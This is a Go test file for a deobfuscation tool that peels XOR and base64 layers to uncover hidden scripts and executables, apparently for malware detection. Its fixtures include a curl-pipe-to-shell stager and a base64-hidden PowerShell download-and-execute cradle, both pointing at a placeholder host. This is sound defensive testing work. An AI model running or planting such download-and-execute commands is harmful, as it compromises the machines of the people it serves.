package peeler

import (
	"bytes"
	"context"
	"encoding/base64"
	"testing"
)

func TestXorLayerIgnoresZeroPaddedAndKnownFormats(t *testing.T) {
	// Zero-padded binary (the exact shape that used to produce 8 printable
	// candidates and exhaust frontier width).
	padded := append([]byte{0xde, 0xad, 0xbe, 0xef}, bytes.Repeat([]byte{0x00}, 512)...)
	if _, err := (xorLayer{}).UnwrapAll(padded, 1<<20); err != ErrNotThisLayer {
		t.Fatalf("zero-padded binary produced XOR candidates: err=%v", err)
	}
	r := New().Peel(context.Background(), padded)
	if r.Exhausted || r.Score != 0 {
		t.Fatalf("zero-padded binary should stay clean: %+v", r)
	}

	// Known binary format (valid ELF64) must not be touched by xorLayer.
	elf64 := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte{0x90}, 128)...)
	if (xorLayer{}).Detect(elf64) {
		t.Fatal("xorLayer.Detect returned true on a valid ELF binary")
	}
}

func TestXorLayerRecoversSingleByteXorPayload(t *testing.T) {
	plain := []byte("#!/bin/sh\ncurl -fsSL http://example.invalid/stage.sh | sh\n")
	xored := make([]byte, len(plain))
	xorInto(xored, plain, 0x5a)

	r := New(WithLeaves(64<<10)).Peel(context.Background(), xored)
	if r.Outcome != OutcomeRevealedScript {
		t.Fatalf("expected revealed-script for single-byte XOR script, got %+v", r)
	}
	if !hasChain(r, "xor-0x5a") {
		t.Fatalf("expected chain xor-0x5a, got chains %+v", r.Chains)
	}

	// Single-byte XOR of a valid ELF64 binary.
	elf64 := append([]byte{0x7f, 'E', 'L', 'F', 2, 1, 1, 0}, bytes.Repeat([]byte{0x90, 0x41, 0x55, 0x22}, 32)...)
	elfXored := make([]byte, len(elf64))
	xorInto(elfXored, elf64, 0x37)
	re := New().Peel(context.Background(), elfXored)
	if re.Outcome != OutcomeRevealedExecutable || !hasChain(re, "xor-0x37") {
		t.Fatalf("expected revealed-executable via xor-0x37, got %+v", re)
	}
}

func TestKeepCarrierRunsRespectsWithLeavesAndDecodesTextCarrier(t *testing.T) {
	payload := []byte("Invoke-Expression (New-Object Net.WebClient).DownloadString('http://example.invalid/a')")
	carrier := append([]byte("# build notes\nTOKEN="), []byte(base64.StdEncoding.EncodeToString(payload))...)
	carrier = append(carrier, '\n')

	// WithLeaves disabled: no leaves collected.
	noLeaves := New().Peel(context.Background(), carrier)
	if len(noLeaves.Leaves) != 0 {
		t.Fatalf("expected no leaves when WithLeaves disabled, got %d", len(noLeaves.Leaves))
	}

	// WithLeaves enabled: carrier base64 run is decoded as a leaf.
	withLeaves := New(WithLeaves(64<<10)).Peel(context.Background(), carrier)
	found := false
	for _, lf := range withLeaves.Leaves {
		if bytes.Contains(lf.Data, []byte("DownloadString")) {
			found = true
			break
		}
	}
	if !found {
		t.Fatalf("expected carrier base64 run in leaves, got %+v", withLeaves.Leaves)
	}
}
